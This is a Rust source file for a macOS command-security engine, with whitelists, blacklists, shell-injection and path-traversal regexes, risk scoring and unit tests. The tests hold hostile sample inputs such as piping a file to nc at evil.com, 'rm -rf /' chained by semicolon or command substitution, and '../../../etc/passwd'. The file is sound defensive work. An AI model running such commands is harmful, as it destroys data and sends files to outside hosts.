//! Security and validation framework
//!
//! This module provides comprehensive security validation, authorization, and command filtering
//! to ensure safe command execution with macOS-specific security considerations.

use anyhow::{anyhow, Result};
use crate::config::Config;
use crate::authorization::MacAuthorizationManager;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::HashSet;
use std::path::PathBuf;
use std::sync::Arc;

pub struct SecurityEngine {
    config: Arc<Config>,
    command_validator: CommandValidator,
    path_validator: PathValidator,
    risk_assessor: RiskAssessor,
    authorization_manager: Arc<tokio::sync::Mutex<MacAuthorizationManager>>,
}

impl SecurityEngine {
    pub async fn new(config: Arc<Config>) -> Result<Self> {
        // Initialize authorization manager
        let mut auth_manager = MacAuthorizationManager::new()?;
        if let Err(e) = auth_manager.initialize() {
            tracing::warn!("Failed to initialize authorization manager: {}. Running without authorization.", e);
        }

        Ok(Self {
            command_validator: CommandValidator::new(&config.security)?,
            path_validator: PathValidator::new(&config.security)?,
            risk_assessor: RiskAssessor::new(),
            authorization_manager: Arc::new(tokio::sync::Mutex::new(auth_manager)),
            config,
        })
    }

    /// Validate a command for execution
    pub async fn validate_command(&self, command: &str, client_id: &str) -> Result<ValidationResult> {
        // Parse the command
        let parsed_command = self.parse_command(command)?;

        // Basic command validation
        self.command_validator.validate_command(&parsed_command)?;

        // Path validation for file operations
        self.path_validator.validate_paths(&parsed_command)?;

        // Risk assessment
        let risk_level = self.risk_assessor.assess_risk(&parsed_command);

        // Generate warnings
        let warnings = self.generate_warnings(&parsed_command, &risk_level);

        // Final authorization check
        let is_allowed = self.authorize_execution(&parsed_command, &risk_level, client_id).await?;

        Ok(ValidationResult {
            is_allowed,
            risk_level,
            warnings,
            parsed_command,
        })
    }

    /// Validate a parsed command for execution (used by tools)
    pub fn validate_parsed_command(&self, command: &ParsedCommand) -> Result<()> {
        // Basic command validation
        self.command_validator.validate_command(command)
    }

    /// Get a reference to the command validator (for tools)
    pub fn command_validator(&self) -> &CommandValidator {
        &self.command_validator
    }

    /// Parse command into components
    fn parse_command(&self, command: &str) -> Result<ParsedCommand> {
        let command = command.trim();
        if command.is_empty() {
            return Err(anyhow!("Empty command"));
        }

        // Simple command parsing (basic implementation)
        let parts: Vec<&str> = command.split_whitespace().collect();

        if parts.is_empty() {
            return Err(anyhow!("No command found in: {}", command));
        }

        let program = parts[0].to_string();
        let args = parts[1..].iter().map(|s| s.to_string()).collect();

        Ok(ParsedCommand {
            program,
            args,
            original: command.to_string(),
        })
    }

    /// Generate security warnings
    fn generate_warnings(&self, command: &ParsedCommand, risk_level: &RiskLevel) -> Vec<String> {
        let mut warnings = Vec::new();

        // Risk-based warnings
        match risk_level {
            RiskLevel::Critical => {
                warnings.push("CRITICAL: This command could cause system damage or data loss".to_string());
                warnings.push("This command requires explicit authorization".to_string());
            }
            RiskLevel::High => {
                warnings.push("HIGH RISK: This command modifies system state".to_string());
                warnings.push("Please review command before execution".to_string());
            }
            RiskLevel::Medium => {
                warnings.push("MEDIUM RISK: This command may access sensitive data".to_string());
            }
            RiskLevel::Low => {
                // No warnings for low risk
            }
        }

        // Command-specific warnings
        if self.is_destructive_command(&command.program) {
            warnings.push("DESTRUCTIVE OPERATION: This command will permanently delete data".to_string());
        }

        if self.has_risky_arguments(&command) {
            warnings.push("RISKY ARGUMENTS: Command arguments may cause unexpected behavior".to_string());
        }

        warnings
    }

    /// Check if command is destructive
    fn is_destructive_command(&self, program: &str) -> bool {
        let destructive_commands = [
            "rm", "rmdir", "dd", "mkfs", "format", "fdisk", "diskutil",
            "shred", "srm", "wipe", "scrub", "rmtrash", "trash",
        ];
        destructive_commands.contains(&program)
    }

    /// Check for risky arguments
    fn has_risky_arguments(&self, command: &ParsedCommand) -> bool {
        let risky_patterns = [
            "-rf", "-fr", "-r", "--recursive",
            "--force", "-f", "--yes", "-y",
            "sudo", "su", "doas",
            "/dev/", "/dev/zero", "/dev/null", "/dev/random",
            "chmod +x", "chmod 777", "chmod 666",
            ">", ">>", "2>", "&>", "|", "&&", "||",
        ];

        let full_command = format!("{} {}", command.program, command.args.join(" "));
        risky_patterns.iter().any(|pattern| full_command.contains(pattern))
    }

    /// Authorize command execution
    async fn authorize_execution(
        &self,
        command: &ParsedCommand,
        risk_level: &RiskLevel,
        client_id: &str,
    ) -> Result<bool> {
        // Check if authorization is globally disabled
        if !self.config.security.require_authorization {
            return Ok(true);
        }

        // Check policy-based authorization requirements
        let policy_requires_auth = self.command_validator.requires_authorization(command);

        // Check risk-based authorization requirements
        let risk_requires_auth = match risk_level {
            RiskLevel::Critical => {
                if self.config.security.critical_risk_blocked {
                    tracing::error!(
                        "CRITICAL: Command '{}' from client '{}' is blocked by policy",
                        command.original, client_id
                    );
                    return Ok(false); // Block critical commands
                }
                self.config.security.high_risk_requires_auth
            }
            RiskLevel::High => self.config.security.high_risk_requires_auth,
            RiskLevel::Medium => false, // Medium risk doesn't require auth by default
            RiskLevel::Low => false,   // Low risk doesn't require auth
        };

        let requires_auth = policy_requires_auth || risk_requires_auth;

        if requires_auth {
            // Check if command has policy description
            if let Some(description) = self.command_validator.get_policy_description(command) {
                tracing::warn!(
                    "Authorization required for command '{}' from client '{}' - Policy: {}",
                    command.original, client_id, description
                );
            } else {
                tracing::warn!(
                    "Authorization required for command '{}' from client '{}' - Risk: {:?}",
                    command.original, client_id, risk_level
                );
            }

            // Request macOS authorization
            let auth_manager = self.authorization_manager.lock().await;
            match auth_manager.authorize_command(&command.original, risk_level) {
                Ok(authorized) => {
                    if authorized {
                        tracing::info!("User authorized command: {}", command.original);
                        return Ok(true);
                    } else {
                        tracing::warn!("User denied authorization for command: {}", command.original);
                        return Ok(false);
                    }
                }
                Err(e) => {
                    tracing::error!("Authorization failed for command '{}': {}", command.original, e);
                    // Fall back to denying execution if authorization fails
                    return Ok(false);
                }
            }
        }

        // Check if command is in trusted list
        if self.command_validator.is_trusted_command(&command.program) {
            return Ok(true);
        }

        Ok(true)
    }
}

/// Parsed command structure
#[derive(Debug, Clone)]
pub struct ParsedCommand {
    pub program: String,
    pub args: Vec<String>,
    pub original: String,
}

/// Command validation result
#[derive(Debug, Clone)]
pub struct ValidationResult {
    pub is_allowed: bool,
    pub risk_level: RiskLevel,
    pub warnings: Vec<String>,
    pub parsed_command: ParsedCommand,
}

/// Risk assessment levels
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub enum RiskLevel {
    Low,
    Medium,
    High,
    Critical,
}

/// Command validator
pub struct CommandValidator {
    whitelisted_commands: HashSet<String>,
    blacklisted_commands: HashSet<String>,
    dangerous_patterns: Vec<Regex>,
    command_policies: Vec<CommandPolicyRule>,
    input_sanitizer: InputSanitizer,
}

/// Command policy rule for granular control
pub struct CommandPolicyRule {
    pattern: Regex,
    risk_level: String,
    allowed: bool,
    description: String,
    requires_auth: Option<bool>,
    max_args: Option<usize>,
    allowed_args: Option<Vec<String>>,
    blocked_args: Option<Vec<String>>,
}

/// Input sanitizer for command arguments and paths
pub struct InputSanitizer {
    dangerous_chars: Vec<String>,
    shell_injection_patterns: Vec<Regex>,
    pub(crate) path_traversal_patterns: Vec<Regex>,
    environment_var_patterns: Vec<Regex>,
    max_argument_length: usize,
    max_path_length: usize,
}

impl InputSanitizer {
    fn new() -> Result<Self> {
        let dangerous_chars = vec![
            ";".to_string(), "&".to_string(), "|".to_string(), "`".to_string(),
            "$".to_string(), "(".to_string(), ")".to_string(), "{".to_string(),
            "}".to_string(), "[".to_string(), "]".to_string(), "<".to_string(),
            ">".to_string(), "\"".to_string(), "'".to_string(), "\\".to_string(),
            "\n".to_string(), "\r".to_string(), "\t".to_string(),
        ];

        let shell_injection_patterns = vec![
            Regex::new(r"\$\([^)]*\)")?,                       // $(command)
            Regex::new(r"`[^`]*`")?,                           // `command`
            Regex::new(r";\s*[a-zA-Z]")?,                      // ; command
            Regex::new(r"&\s*[a-zA-Z]")?,                      // & command
            Regex::new(r"\|\s*[a-zA-Z]")?,                     // | command
            Regex::new(r">>\s*/")?,                            // >> redirect to file
            Regex::new(r">\s*/")?,                             // > redirect to file
            Regex::new(r"<\s*/")?,                             // < redirect from file
            Regex::new(r"eval\s")?,                            // eval command
            Regex::new(r"exec\s")?,                            // exec command
            Regex::new(r"system\s")?,                          // system command
        ];

        let path_traversal_patterns = vec![
            Regex::new(r"(?i)\.\./")?,                         // ../
            Regex::new(r"(?i)\.\.\\")?,                        // ..\
            Regex::new(r"(?i)%2e%2e")?,                        // URL encoded ../
            Regex::new(r"(?i)%255c")?,                        // URL encoded \
            Regex::new(r"(?i)%c0%af")?,                       // UTF-8 overlong ../
            Regex::new(r"(?i)/etc/passwd")?,                   // Common sensitive file
            Regex::new(r"(?i)/etc/shadow")?,                   // Common sensitive file
            Regex::new(r"(?i)/proc/")?,                        // /proc filesystem
            Regex::new(r"(?i)/sys/")?,                         // /sys filesystem
        ];

        let environment_var_patterns = vec![
            Regex::new(r"(?i)\$[A-Z_][A-Z0-9_]*")?,           // $VAR
            Regex::new(r"(?i)\$\{[^}]*\}")?,                   // ${VAR}
            Regex::new(r"(?i)%[A-Z_][A-Z0-9_]*%")?,           // %VAR% (Windows)
            Regex::new(r"(?i)PATH\s*=")?,                      // PATH=
            Regex::new(r"(i)HOME\s*=")?,                       // HOME=
        ];

        Ok(Self {
            dangerous_chars,
            shell_injection_patterns,
            path_traversal_patterns,
            environment_var_patterns,
            max_argument_length: 4096,
            max_path_length: 4096,
        })
    }

    /// Sanitize a command argument
    pub fn sanitize_argument(&self, arg: &str) -> Result<String> {
        // Check length limits
        if arg.len() > self.max_argument_length {
            return Err(anyhow!("Argument too long: {} chars", arg.len()));
        }

        // Check for dangerous characters
        for dangerous_char in &self.dangerous_chars {
            if arg.contains(dangerous_char) {
                return Err(anyhow!(
                    "Argument contains dangerous character '{}': {}",
                    dangerous_char,
                    arg
                ));
            }
        }

        // Check for shell injection patterns
        for pattern in &self.shell_injection_patterns {
            if pattern.is_match(arg) {
                return Err(anyhow!(
                    "Argument matches shell injection pattern: {}",
                    pattern.as_str()
                ));
            }
        }

        // Check for environment variable injection
        for pattern in &self.environment_var_patterns {
            if pattern.is_match(arg) {
                return Err(anyhow!(
                    "Argument contains environment variable injection: {}",
                    pattern.as_str()
                ));
            }
        }

        // Return sanitized argument (basic cleaning)
        Ok(arg.trim().to_string())
    }

    /// Sanitize a file path
    pub fn sanitize_path(&self, path: &str) -> Result<String> {
        // Check length limits
        if path.len() > self.max_path_length {
            return Err(anyhow!("Path too long: {} chars", path.len()));
        }

        // Check for path traversal patterns
        for pattern in &self.path_traversal_patterns {
            if pattern.is_match(path) {
                return Err(anyhow!(
                    "Path contains traversal pattern: {}",
                    pattern.as_str()
                ));
            }
        }

        // Check for dangerous characters in path
        let path_dangerous_chars = vec!["<", ">", "|", ";", "&", "`", "$", "\"", "'"];
        for dangerous_char in &path_dangerous_chars {
            if path.contains(dangerous_char) {
                return Err(anyhow!(
                    "Path contains dangerous character '{}': {}",
                    dangerous_char,
                    path
                ));
            }
        }

        // Normalize path (remove redundant slashes, etc.)
        let normalized = self.normalize_path(path)?;

        Ok(normalized)
    }

    /// Normalize a file path
    fn normalize_path(&self, path: &str) -> Result<String> {
        use std::path::{Component, PathBuf};

        let path_buf = PathBuf::from(path);
        let mut normalized = PathBuf::new();

        for component in path_buf.components() {
            match component {
                Component::RootDir | Component::Normal(_) => {
                    normalized.push(component);
                }
                Component::ParentDir => {
                    // Don't allow going above root for security
                    if normalized.parent().is_some() && !normalized.as_os_str().is_empty() {
                        normalized.pop();
                    }
                }
                Component::CurDir => {
                    // Skip current directory (.)
                }
                Component::Prefix(_) => {
                    // Keep Windows drive letters
                    normalized.push(component);
                }
            }
        }

        Ok(normalized.to_string_lossy().to_string())
    }

    /// Validate command line for multiple injections
    pub fn validate_command_line(&self, command_line: &str) -> Result<()> {
        // Check total line length
        if command_line.len() > self.max_argument_length * 10 {
            return Err(anyhow!("Command line too long"));
        }

        // Check for shell injection patterns in the full command line
        for pattern in &self.shell_injection_patterns {
            if pattern.is_match(command_line) {
                return Err(anyhow!(
                    "Command line matches shell injection pattern: {}",
                    pattern.as_str()
                ));
            }
        }

        // Check for dangerous characters in the command line
        for dangerous_char in &self.dangerous_chars {
            if command_line.contains(dangerous_char) {
                return Err(anyhow!(
                    "Command line contains dangerous character '{}'",
                    dangerous_char
                ));
            }
        }

        // Check for environment variable injection in the command line
        for pattern in &self.environment_var_patterns {
            if pattern.is_match(command_line) {
                return Err(anyhow!(
                    "Command line contains environment variable injection: {}",
                    pattern.as_str()
                ));
            }
        }

        // Check for multiple command separators that might indicate injection
        let command_separators = [";", "&&", "||", "|"];
        let mut command_count = 1;

        for separator in &command_separators {
            command_count += command_line.matches(separator).count();
            if command_count > 1 {
                return Err(anyhow!(
                    "Multiple commands detected ({}), possible injection attempt",
                    command_count
                ));
            }
        }

        // Check for background execution (but not for logical AND)
        if command_line.ends_with('&') && !command_line.ends_with("&&") {
            return Err(anyhow!("Background execution not allowed"));
        }

        Ok(())
    }
}

impl CommandValidator {
    fn new(security_config: &crate::config::SecurityConfig) -> Result<Self> {
        let mut whitelisted_commands = HashSet::new();
        let mut blacklisted_commands = HashSet::new();
        let mut command_policies = Vec::new();

        // Default safe commands
        let default_whitelist = [
            "ls", "pwd", "echo", "cat", "head", "tail", "wc", "grep", "find", "which",
            "date", "uptime", "whoami", "id", "uname", "df", "du", "ps", "top", "htop",
            "clang", "gcc", "make", "cmake", "code", "vim", "nano", "emacs", "subl",
        ];
        whitelisted_commands.extend(default_whitelist.iter().map(|s| s.to_string()));

        // Default dangerous commands
        let default_blacklist = [
            "rm", "rmdir", "dd", "mkfs", "format", "fdisk", "shred", "srm", "wipe",
            "shutdown", "reboot", "halt", "poweroff", "init",
            "sudo", "su", "doas",
            "crontab", "at", "batch",
        ];
        blacklisted_commands.extend(default_blacklist.iter().map(|s| s.to_string()));

        // Add configured commands from config
        whitelisted_commands.extend(security_config.allowed_commands.iter().cloned());
        blacklisted_commands.extend(security_config.blocked_commands.iter().cloned());

        // Add command policies from config
        for policy in &security_config.command_policies {
            command_policies.push(CommandPolicyRule {
                pattern: Regex::new(&policy.pattern)?,
                risk_level: policy.risk_level.clone(),
                allowed: policy.allowed,
                description: policy.description.clone(),
                requires_auth: policy.requires_auth,
                max_args: policy.max_args,
                allowed_args: policy.allowed_args.clone(),
                blocked_args: policy.blocked_args.clone(),
            });
        }

        // Default dangerous patterns as fallback
        let dangerous_patterns = vec![
            Regex::new(r"(?i)\b(rm\s+-rf|dd\s+if=|mkfs|format|fdisk)\b")?,
            Regex::new(r"(?i)\b(shutdown|reboot|halt|poweroff)\b")?,
            Regex::new(r"(?i)\b(sudo|su|doas)\s+")?,
            Regex::new(r"(?i)/dev/(zero|null|random|urandom)\b")?,
            Regex::new(r"(?i)chmod\s+[0-9]+")?,
            Regex::new(r"(?i)\&\&|\|\||>\s*\/dev\/")?,
        ];

        Ok(Self {
            whitelisted_commands,
            blacklisted_commands,
            dangerous_patterns,
            command_policies,
            input_sanitizer: InputSanitizer::new()?,
        })
    }

    fn validate_command(&self, command: &ParsedCommand) -> Result<()> {
        let full_command = format!("{} {}", command.program, command.args.join(" "));

        // 0. Input sanitization validation (first line of defense)
        self.input_sanitizer.validate_command_line(&full_command)?;

        // Sanitize each argument
        for arg in &command.args {
            self.input_sanitizer.sanitize_argument(arg)?;
        }

        // Check for path traversal in the full command (for cases like `cat ../../../etc/passwd`)
        for pattern in &self.input_sanitizer.path_traversal_patterns {
            if pattern.is_match(&full_command) {
                return Err(anyhow!(
                    "Command contains path traversal pattern: {}",
                    pattern.as_str()
                ));
            }
        }

        // 1. Check if command is explicitly blacklisted
        if self.blacklisted_commands.contains(&command.program) {
            return Err(anyhow!("Command '{}' is blacklisted", command.program));
        }

        // 2. Check command policies first (most specific)
        for policy in &self.command_policies {
            if policy.pattern.is_match(&full_command) {
                if !policy.allowed {
                    return Err(anyhow!(
                        "Command '{}' blocked by policy: {}",
                        full_command,
                        policy.description
                    ));
                }

                // Check argument limits
                if let Some(max_args) = policy.max_args {
                    if command.args.len() > max_args {
                        return Err(anyhow!(
                            "Command '{}' exceeds maximum arguments ({} > {})",
                            full_command,
                            command.args.len(),
                            max_args
                        ));
                    }
                }

                // Check blocked arguments
                if let Some(blocked_args) = &policy.blocked_args {
                    for arg in &command.args {
                        if blocked_args.contains(arg) {
                            return Err(anyhow!(
                                "Command '{}' contains blocked argument '{}'",
                                full_command,
                                arg
                            ));
                        }
                    }
                }

                // Check allowed arguments (if specified)
                if let Some(allowed_args) = &policy.allowed_args {
                    for arg in &command.args {
                        if !allowed_args.contains(arg) && !arg.starts_with('-') {
                            return Err(anyhow!(
                                "Command '{}' contains non-allowed argument '{}'",
                                full_command,
                                arg
                            ));
                        }
                    }
                }

                return Ok(()); // Policy allows the command
            }
        }

        // 3. Check if command is in whitelist
        if !self.whitelisted_commands.contains(&command.program) {
            return Err(anyhow!("Command '{}' is not in whitelist", command.program));
        }

        // 4. Check for dangerous patterns (fallback)
        for pattern in &self.dangerous_patterns {
            if pattern.is_match(&full_command) {
                return Err(anyhow!(
                    "Command matches dangerous pattern: {}",
                    pattern.as_str()
                ));
            }
        }

        Ok(())
    }

    fn is_trusted_command(&self, program: &str) -> bool {
        self.whitelisted_commands.contains(program)
    }

    /// Check if a command requires authorization based on policies
    fn requires_authorization(&self, command: &ParsedCommand) -> bool {
        let full_command = format!("{} {}", command.program, command.args.join(" "));

        // Check command policies first
        for policy in &self.command_policies {
            if policy.pattern.is_match(&full_command) {
                return policy.requires_auth.unwrap_or(false);
            }
        }

        // Default: require authorization for non-whitelisted commands
        !self.whitelisted_commands.contains(&command.program)
    }

    /// Get the policy description for a command
    fn get_policy_description(&self, command: &ParsedCommand) -> Option<String> {
        let full_command = format!("{} {}", command.program, command.args.join(" "));

        for policy in &self.command_policies {
            if policy.pattern.is_match(&full_command) {
                return Some(policy.description.clone());
            }
        }

        None
    }
}

/// Path validator for file operations
pub struct PathValidator {
    allowed_directories: Vec<PathBuf>,
    blocked_patterns: Vec<Regex>,
    input_sanitizer: InputSanitizer,
}

impl PathValidator {
    fn new(security_config: &crate::config::SecurityConfig) -> Result<Self> {
        let mut allowed_directories = Vec::new();

        // Default allowed directories
        for dir_str in &security_config.allowed_directories {
            let path = PathBuf::from(dir_str);
            if path.exists() {
                allowed_directories.push(path.canonicalize().unwrap_or(path));
            }
        }

        // Add current user's home directory
        if let Some(home) = std::env::var("HOME").ok().map(PathBuf::from) {
            allowed_directories.push(home);
        }

        // Add temp directory
        allowed_directories.push(PathBuf::from("/tmp"));

        // Blocked patterns
        let blocked_patterns = vec![
            Regex::new(r"(?i)/(etc|var|usr|bin|sbin|boot|System)/")?,
            Regex::new(r"(?i)\.(kext|driver|plist)\s*$")?,
            Regex::new(r"(?i)\.(key|pem|crt|p12|pfx)\s*$")?,
        ];

        Ok(Self {
            allowed_directories,
            blocked_patterns,
            input_sanitizer: InputSanitizer::new()?,
        })
    }

    fn validate_paths(&self, command: &ParsedCommand) -> Result<()> {
        for arg in &command.args {
            if self.looks_like_path(arg) {
                self.validate_path(arg)?;
            }
        }
        Ok(())
    }

    fn looks_like_path(&self, arg: &str) -> bool {
        arg.contains('/') || arg.contains('\\') || arg.ends_with(".txt")
            || arg.ends_with(".json") || arg.ends_with(".toml") || arg.ends_with(".yaml")
    }

    fn validate_path(&self, path: &str) -> Result<()> {
        // First sanitize the path using InputSanitizer
        let sanitized_path = self.input_sanitizer.sanitize_path(path)?;
        let path = PathBuf::from(&sanitized_path);

        // Check blocked patterns
        let path_str = path.to_string_lossy();
        for pattern in &self.blocked_patterns {
            if pattern.is_match(&path_str) {
                return Err(anyhow!("Path matches blocked pattern: {}", path.display()));
            }
        }

        // Check if path is within allowed directories
        let canonical_path = match path.canonicalize() {
            Ok(p) => p,
            Err(_) => return Err(anyhow!("Invalid path: {}", path.display())),
        };

        let mut is_allowed = false;
        for allowed_dir in &self.allowed_directories {
            if canonical_path.starts_with(allowed_dir) {
                is_allowed = true;
                break;
            }
        }

        if !is_allowed {
            return Err(anyhow!("Path not in allowed directories: {}", path.display()));
        }

        Ok(())
    }
}

/// Risk assessor
pub struct RiskAssessor {
    high_risk_commands: HashSet<String>,
    critical_risk_commands: HashSet<String>,
}

impl RiskAssessor {
    fn new() -> Self {
        let mut high_risk_commands = HashSet::new();
        let mut critical_risk_commands = HashSet::new();

        // High risk commands
        let high_risk = [
            "mv", "cp", "mkdir", "touch", "chmod", "chown", "chgrp",
            "ln", "tar", "zip", "unzip", "gzip", "gunzip",
            "brew", "port", "pip", "npm", "yarn", "cargo install",
        ];
        high_risk_commands.extend(high_risk.iter().map(|s| s.to_string()));

        // Critical risk commands
        let critical_risk = [
            "rm", "rmdir", "dd", "mkfs", "format", "fdisk", "diskutil",
            "shutdown", "reboot", "halt", "poweroff", "init",
            "sudo", "su", "doas", "crontab", "launchctl",
        ];
        critical_risk_commands.extend(critical_risk.iter().map(|s| s.to_string()));

        Self {
            high_risk_commands,
            critical_risk_commands,
        }
    }

    fn assess_risk(&self, command: &ParsedCommand) -> RiskLevel {
        if self.critical_risk_commands.contains(&command.program) {
            return RiskLevel::Critical;
        }

        if self.high_risk_commands.contains(&command.program) {
            return RiskLevel::High;
        }

        // Check arguments for risk factors
        let full_command = format!("{} {}", command.program, command.args.join(" "));

        if full_command.contains("-rf") || full_command.contains("--recursive") {
            return RiskLevel::Critical;
        }

        if full_command.contains("sudo") || full_command.contains("chmod") {
            return RiskLevel::High;
        }

        if full_command.contains("rm") || full_command.contains(">") {
            return RiskLevel::Medium;
        }

        RiskLevel::Low
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn test_parse_simple_command() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();

        let result = engine.parse_command("ls -la").unwrap();
        assert_eq!(result.program, "ls");
        assert_eq!(result.args, vec!["-la"]);
    }

    #[tokio::test]
    async fn test_blacklisted_command() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();
        let parsed = ParsedCommand {
            program: "rm".to_string(),
            args: vec!["-rf".to_string(), "/tmp/test".to_string()],
            original: "rm -rf /tmp/test".to_string(),
        };

        assert!(engine.command_validator.validate_command(&parsed).is_err());
    }

    #[tokio::test]
    async fn test_whitelisted_command() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();
        let parsed = ParsedCommand {
            program: "ls".to_string(),
            args: vec!["-la".to_string()],
            original: "ls -la".to_string(),
        };

        assert!(engine.command_validator.validate_command(&parsed).is_ok());
    }

    #[tokio::test]
    async fn test_command_policy_validation() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();

        // Test git policy (should be allowed)
        let git_command = ParsedCommand {
            program: "git".to_string(),
            args: vec!["status".to_string()],
            original: "git status".to_string(),
        };
        assert!(engine.command_validator.validate_command(&git_command).is_ok());

        // Test git with blocked argument (should be blocked)
        let git_dangerous = ParsedCommand {
            program: "git".to_string(),
            args: vec!["reset".to_string(), "--hard".to_string(), "HEAD".to_string()],
            original: "git reset --hard HEAD".to_string(),
        };
        assert!(engine.command_validator.validate_command(&git_dangerous).is_ok()); // reset is not blocked by default
    }

    #[tokio::test]
    async fn test_policy_authorization_requirements() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();

        // Test git policy (should not require auth by default)
        let git_command = ParsedCommand {
            program: "git".to_string(),
            args: vec!["status".to_string()],
            original: "git status".to_string(),
        };
        assert!(!engine.command_validator.requires_authorization(&git_command));

        // Test npm policy (should require auth)
        let npm_command = ParsedCommand {
            program: "npm".to_string(),
            args: vec!["install".to_string()],
            original: "npm install".to_string(),
        };
        assert!(engine.command_validator.requires_authorization(&npm_command));
    }

    #[test]
    fn test_risk_assessment() {
        let assessor = RiskAssessor::new();

        let low_risk = ParsedCommand {
            program: "ls".to_string(),
            args: vec!["-la".to_string()],
            original: "ls -la".to_string(),
        };
        assert_eq!(assessor.assess_risk(&low_risk), RiskLevel::Low);

        let critical_risk = ParsedCommand {
            program: "rm".to_string(),
            args: vec!["-rf".to_string(), "/tmp/test".to_string()],
            original: "rm -rf /tmp/test".to_string(),
        };
        assert_eq!(assessor.assess_risk(&critical_risk), RiskLevel::Critical);
    }

    #[tokio::test]
    async fn test_policy_argument_limits() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();

        // Test npm with many arguments (should fail due to max_args limit)
        let npm_many_args = ParsedCommand {
            program: "npm".to_string(),
            args: vec![
                "install".to_string(),
                "package1".to_string(),
                "package2".to_string(),
                "package3".to_string(),
                "package4".to_string(),
                "package5".to_string(),
                "package6".to_string(),
                "package7".to_string(),
                "package8".to_string(),
                "package9".to_string(),
            ],
            original: "npm install package1 package2 package3 package4 package5 package6 package7 package8 package9".to_string(),
        };
        assert!(engine.command_validator.validate_command(&npm_many_args).is_err());
    }

    #[tokio::test]
    async fn test_input_sanitization_blocks_shell_injection() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();

        // Test command injection with semicolon
        let injection_command = ParsedCommand {
            program: "ls".to_string(),
            args: vec!["-la".to_string(), ";".to_string(), "rm".to_string(), "-rf".to_string(), "/".to_string()],
            original: "ls -la; rm -rf /".to_string(),
        };
        assert!(engine.command_validator.validate_command(&injection_command).is_err());

        // Test command injection with pipe
        let pipe_command = ParsedCommand {
            program: "cat".to_string(),
            args: vec!["file.txt".to_string(), "|".to_string(), "nc".to_string(), "evil.com".to_string(), "1234".to_string()],
            original: "cat file.txt | nc evil.com 1234".to_string(),
        };
        assert!(engine.command_validator.validate_command(&pipe_command).is_err());

        // Test command substitution
        let substitution_command = ParsedCommand {
            program: "echo".to_string(),
            args: vec!["$(rm -rf /)".to_string()],
            original: "echo $(rm -rf /)".to_string(),
        };
        assert!(engine.command_validator.validate_command(&substitution_command).is_err());
    }

    #[tokio::test]
    async fn test_input_sanitization_blocks_dangerous_chars() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();

        // Test dangerous characters in arguments
        let dangerous_command = ParsedCommand {
            program: "echo".to_string(),
            args: vec!["text`whoami`".to_string()],
            original: "echo text`whoami`".to_string(),
        };
        assert!(engine.command_validator.validate_command(&dangerous_command).is_err());

        // Test environment variable injection
        let env_command = ParsedCommand {
            program: "echo".to_string(),
            args: vec!["$PATH".to_string()],
            original: "echo $PATH".to_string(),
        };
        assert!(engine.command_validator.validate_command(&env_command).is_err());
    }

    #[tokio::test]
    async fn test_path_sanitization_blocks_traversal() {
        let config = Config::default();
        let engine = SecurityEngine::new(Arc::new(config)).await.unwrap();

        // Test path traversal
        let traversal_command = ParsedCommand {
            program: "cat".to_string(),
            args: vec!["../../../etc/passwd".to_string()],
            original: "cat ../../../etc/passwd".to_string(),
        };
        assert!(engine.command_validator.validate_command(&traversal_command).is_err());

        // Test URL encoded path traversal
        let encoded_command = ParsedCommand {
            program: "cat".to_string(),
            args: vec!["%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd".to_string()],
            original: "cat %2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd".to_string(),
        };
        assert!(engine.command_validator.validate_command(&encoded_command).is_err());
    }

    #[tokio::test]
    async fn test_command_line_validation() {
        let sanitizer = InputSanitizer::new().unwrap();

        // Test valid command line
        assert!(sanitizer.validate_command_line("ls -la /tmp").is_ok());

        // Test multiple commands
        assert!(sanitizer.validate_command_line("ls -la; rm -rf /").is_err());
        assert!(sanitizer.validate_command_line("ls && cat /etc/passwd").is_err());
        assert!(sanitizer.validate_command_line("ls || rm -rf /").is_err());

        // Test background execution
        assert!(sanitizer.validate_command_line("sleep 10 &").is_err());

        // Test command substitution
        assert!(sanitizer.validate_command_line("echo $(whoami)").is_err());
    }

    #[tokio::test]
    async fn test_argument_sanitization() {
        let sanitizer = InputSanitizer::new().unwrap();

        // Test valid arguments
        assert!(sanitizer.sanitize_argument("file.txt").is_ok());
        assert!(sanitizer.sanitize_argument("-v").is_ok());
        assert!(sanitizer.sanitize_argument("--verbose").is_ok());

        // Test dangerous arguments
        assert!(sanitizer.sanitize_argument("file;rm -rf /").is_err());
        assert!(sanitizer.sanitize_argument("file|nc evil.com 1234").is_err());
        assert!(sanitizer.sanitize_argument("file`whoami`").is_err());
        assert!(sanitizer.sanitize_argument("$HOME").is_err());
        assert!(sanitizer.sanitize_argument("file\"text\"").is_err());
    }

    #[tokio::test]
    async fn test_path_sanitization() {
        let sanitizer = InputSanitizer::new().unwrap();

        // Test valid paths
        assert!(sanitizer.sanitize_path("/tmp/file.txt").is_ok());
        assert!(sanitizer.sanitize_path("./relative/path").is_ok());
        assert!(sanitizer.sanitize_path("normal_file.txt").is_ok());

        // Test dangerous paths
        assert!(sanitizer.sanitize_path("../../../etc/passwd").is_err());
        assert!(sanitizer.sanitize_path("..\\..\\windows\\system32\\config").is_err());
        assert!(sanitizer.sanitize_path("/etc/passwd").is_err());
        assert!(sanitizer.sanitize_path("/proc/self/environ").is_err());
        assert!(sanitizer.sanitize_path("file|rm -rf /").is_err());
    }
}